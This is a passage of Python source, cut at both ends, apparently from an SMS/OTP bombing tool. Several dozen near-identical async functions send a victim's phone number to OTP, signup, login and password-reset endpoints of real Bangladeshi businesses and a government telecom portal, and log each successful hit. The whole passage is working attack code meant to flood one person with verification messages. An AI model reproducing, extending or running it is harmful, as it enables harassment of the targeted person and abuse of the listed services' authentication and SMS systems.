            async with self.session.get(url, json=None, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_36 - bikroy.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_36 - bikroy.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_37(self):
        target = self.target
        url = "https://cms.beautybooth.com.bd/api/v2/auth/register-new".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_37 - cms.beautybooth.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_37 - cms.beautybooth.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_38(self):
        target = self.target
        url = "https://cms.beta.praavahealth.com/api/v2/user/register/".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_38 - cms.beta.praavahealth.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_38 - cms.beta.praavahealth.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_39(self):
        target = self.target
        url = "https://fabrilifess.com/api/wp-json/wc/v2/user/register".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_39 - fabrilifess.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_39 - fabrilifess.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_40(self):
        target = self.target
        url = "https://www.bdstall.com/userRegistration/save_otp_info/".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_40 - www.bdstall.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_40 - www.bdstall.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_41(self):
        target = self.target
        url = "https://api-merchant.carrybee.com/api/v2/forget-password".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_41 - api-merchant.carrybee.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_41 - api-merchant.carrybee.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_42(self):
        target = self.target
        url = "https://fundesh.com.bd/api/auth/generateOTP?service_key=".replace("{phone}", target)
        try:
            async with self.session.get(url, json=None, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_42 - fundesh.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_42 - fundesh.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_43(self):
        target = self.target
        url = "https://mybtcl.btcl.gov.bd/api/bcare/anonym/sendOTP.json".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_43 - mybtcl.btcl.gov.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_43 - mybtcl.btcl.gov.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_44(self):
        target = self.target
        url = "https://mybtcl.btcl.gov.bd/api/ecare/anonym/sendOTP.json".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_44 - mybtcl.btcl.gov.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_44 - mybtcl.btcl.gov.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_45(self):
        target = self.target
        url = "https://ultimateasiteapi.com/api/forget-customer-password".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_45 - ultimateasiteapi.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_45 - ultimateasiteapi.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_46(self):
        target = self.target
        url = "https://api.mygp.cinematic.mobi/api/v1/send-common-otp/88{phone}/".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_46 - api.mygp.cinematic.mobi", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_46 - api.mygp.cinematic.mobi", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_47(self):
        target = self.target
        url = "https://api.chardike.com/api/3f8d1e74-9a5c-4f2d-a7b1-6c8e2d91f4ab/".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_47 - api.chardike.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_47 - api.chardike.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_48(self):
        target = self.target
        url = "https://api.mygp.cinematic.mobi/api/v1/send-common-otp/wap/{phone}".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_48 - api.mygp.cinematic.mobi", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_48 - api.mygp.cinematic.mobi", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_49(self):
        target = self.target
        url = "https://bajistar.com:1443/public/api/v1/getOtp?recipient=88{phone}".replace("{phone}", target)
        try:
            async with self.session.get(url, json=None, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_49 - bajistar.com:1443", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_49 - bajistar.com:1443", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_50(self):
        target = self.target
        url = "https://fabrilifess.com/api/wp-json/wc/v2/user/phone-login/{phone}".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_50 - fabrilifess.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_50 - fabrilifess.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_51(self):
        target = self.target
        url = "https://ali2bd-api.service.moveon.global/api/consumer/v1/auth/login".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_51 - ali2bd-api.service.moveon.global", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_51 - ali2bd-api.service.moveon.global", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_52(self):
        target = self.target
        url = "https://distribution.hishabee.business/api/app/v1/auth/number-check".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"number": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_52 - distribution.hishabee.business", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_52 - distribution.hishabee.business", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_53(self):
        target = self.target
        url = "https://api.ecommerce.esquireelectronicsltd.com/api/otp/generate-otp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_53 - api.ecommerce.esquireelectronicsltd.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_53 - api.ecommerce.esquireelectronicsltd.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_54(self):
        target = self.target
        url = "https://api.ghoorilearning.com/api/auth/signup/otp?_app_platform=web".replace("{phone}", target)
        try:
            async with self.session.get(url, json=None, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_54 - api.ghoorilearning.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_54 - api.ghoorilearning.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_55(self):
        target = self.target
        url = "https://othoba.com/registerresult/5?returnUrl=%2F&phoneNumber={phone}".replace("{phone}", target)
        try:
            async with self.session.get(url, json=None, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_55 - othoba.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_55 - othoba.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_56(self):
        target = self.target
        url = "https://tethys.trucklagbe.com/tl_gateway/tl_login/128/checkUserStatus".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_56 - tethys.trucklagbe.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_56 - tethys.trucklagbe.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_57(self):
        target = self.target
        url = "https://storeapi.electronicsbangladesh.com/api/auth/send-otp-for-login".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_57 - storeapi.electronicsbangladesh.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_57 - storeapi.electronicsbangladesh.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_58(self):
        target = self.target
        url = "https://api-dynamic.chorki.com/v1/auth/login?country=BD&platform=mobile".replace("{phone}", target)
        try:
            async with self.session.get(url, json=None, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_58 - api-dynamic.chorki.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_58 - api-dynamic.chorki.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_59(self):
        target = self.target
        url = "https://api.cartup.com/customer/api/v1/customer/auth/new-onboard/signup".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_59 - api.cartup.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_59 - api.cartup.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_60(self):
        target = self.target
        url = "https://api.redx.com.bd/v1/merchant/registration/generate-registration-otp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_60 - api.redx.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_60 - api.redx.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_61(self):
        target = self.target
        url = "https://medai-app.medaicloud.live/api/v1/accounts/user/continue_with_phone".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_61 - medai-app.medaicloud.live", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_61 - medai-app.medaicloud.live", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_62(self):
        target = self.target
        url = "https://api.khaasfood.com/api/app/one-time-passwords/token?username={phone}".replace("{phone}", target)
        try:
            async with self.session.get(url, json=None, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_62 - api.khaasfood.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_62 - api.khaasfood.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_63(self):
        target = self.target
        url = "https://api.deeptoplay.com/v2/auth/login?country=BD&platform=web&language=en".replace("{phone}", target)
        try:
            async with self.session.get(url, json=None, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_63 - api.deeptoplay.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_63 - api.deeptoplay.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_64(self):
        target = self.target
        url = "https://api.win2gain.com/api/Users/RequestOtp?msisdn={phone}&otpEvent=SignUp".replace("{phone}", target)
        try:
            async with self.session.get(url, json={"msisdn": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_64 - api.win2gain.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_64 - api.win2gain.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_65(self):
        target = self.target
        url = "https://api.ghoorilearning.com/api/auth/signup/otp?_app_platform=web&_lang=bn".replace("{phone}", target)
        try:
            async with self.session.get(url, json=None, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_65 - api.ghoorilearning.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_65 - api.ghoorilearning.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_66(self):
        target = self.target
        url = "https://backoffice.ecourier.com.bd/api/web/individual-send-otp?mobile={phone}".replace("{phone}", target)
        try:
            async with self.session.get(url, json=None, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_66 - backoffice.ecourier.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_66 - backoffice.ecourier.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_67(self):
        target = self.target
        url = "https://api.bdkepler.com/api_middleware-0.0.1-RELEASE/registration-generate-otp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_67 - api.bdkepler.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_67 - api.bdkepler.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_68(self):
        target = self.target
        url = "https://api.win2gain.com/api/Users/RequestOtp?msisdn=880{phone}&otpEvent=SignUp".replace("{phone}", target)
        try:
            async with self.session.get(url, json={"msisdn": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_68 - api.win2gain.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_68 - api.win2gain.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_69(self):
        target = self.target
        url = "https://meenabazardev.com/api/mobile/front/send/otp?CellPhone={phone}&type=login".replace("{phone}", target)
        try:
            async with self.session.get(url, json=None, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_69 - meenabazardev.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_69 - meenabazardev.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_70(self):
        target = self.target
        url = "https://bikroy.com/data/phone_number_login/verifications/phone_login?phone={phone}".replace("{phone}", target)
        try:
            async with self.session.get(url, json={"number": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_70 - bikroy.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_70 - bikroy.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_71(self):
        target = self.target
        url = "https://mybdjobsorchestrator.bdjobs.com/api/CreateAccountOrchestrator/CreateAccount".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_71 - mybdjobsorchestrator.bdjobs.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_71 - mybdjobsorchestrator.bdjobs.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_72(self):
        target = self.target
        url = "https://api.ecommerce.esquireelectronicsltd.com/api/user/check-user-for-registration".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_72 - api.ecommerce.esquireelectronicsltd.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_72 - api.ecommerce.esquireelectronicsltd.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_73(self):
        target = self.target
        url = "https://api-dynamic.bioscopelive.com/v2/auth/login?country=BD&platform=web&language=en".replace("{phone}", target)
        try:
            async with self.session.get(url, json=None, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_73 - api-dynamic.bioscopelive.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_73 - api-dynamic.bioscopelive.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_74(self):
        target = self.target
        url = "https://go-app.paperfly.com.bd/merchant/api/react/registration/request_registration.php".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_74 - go-app.paperfly.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_74 - go-app.paperfly.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_75(self):
        target = self.target
        url = "http://103.4.145.86:8096/api/app/v1/otp/send".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_75 - 103.4.145.86:8096", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_75 - 103.4.145.86:8096", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_76(self):
        target = self.target
        url = "https://accountkit.sheba.xyz/api/shoot-otp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_76 - accountkit.sheba.xyz", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_76 - accountkit.sheba.xyz", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_77(self):
        target = self.target
        url = "https://admin.china2bd.com.bd/api/send-otp/".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_77 - admin.china2bd.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_77 - admin.china2bd.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_78(self):
        target = self.target
        url = "https://admin.shebaelectronics.co/api/customer/register/send-otp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_78 - admin.shebaelectronics.co", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_78 - admin.shebaelectronics.co", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_79(self):
        target = self.target
        url = "https://api-merchant.carrybee.com/api/v2/merchant/register".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_79 - api-merchant.carrybee.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_79 - api-merchant.carrybee.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_80(self):
        target = self.target
        url = "https://api.apex4u.com/api/auth/login".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_80 - api.apex4u.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_80 - api.apex4u.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_81(self):
        target = self.target
        url = "https://api.binge.buzz/api/v4/auth/otp/send".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_81 - api.binge.buzz", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_81 - api.binge.buzz", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_82(self):
        target = self.target
        url = "https://api.doctime.com.bd/api/authenticate".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_82 - api.doctime.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_82 - api.doctime.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_83(self):
        target = self.target
        url = "https://api.englishmojabd.com/api/v1/auth/login".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_83 - api.englishmojabd.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_83 - api.englishmojabd.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_84(self):
        target = self.target
        url = "https://api.garibookadmin.com/api/v3/user/login".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_84 - api.garibookadmin.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_84 - api.garibookadmin.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_85(self):
        target = self.target
        url = "https://api.garibookadmin.com/api/v4/user/login".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_85 - api.garibookadmin.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_85 - api.garibookadmin.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_86(self):
        target = self.target
        url = "https://api.hishabexpress.com/login/status".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_86 - api.hishabexpress.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_86 - api.hishabexpress.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_87(self):
        target = self.target
        url = "https://api.hishabpati.com/api/v1/merchant/register/otp/v2".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_87 - api.hishabpati.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_87 - api.hishabpati.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_88(self):
        target = self.target
        url = "https://api.kabbik.com/v1/auth/otpnew".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_88 - api.kabbik.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_88 - api.kabbik.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_89(self):
        target = self.target
        url = "https://api.kabbik.com/v1/auth/otpnew2".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_89 - api.kabbik.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_89 - api.kabbik.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_90(self):
        target = self.target
        url = "https://api.kfcbd.com/register".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_90 - api.kfcbd.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_90 - api.kfcbd.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_91(self):
        target = self.target
        url = "https://api.mygp.cinematic.mobi/api/v1/otp/88{phone}/SBENT_3GB7D".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_NEW_91 - api.mygp.cinematic.mobi", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_NEW_91 - api.mygp.cinematic.mobi", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_92(self):
        target = self.target
        url = "https://api.osudpotro.com/api/v1/users/send_otp".replace("{phone}", target)
        try:
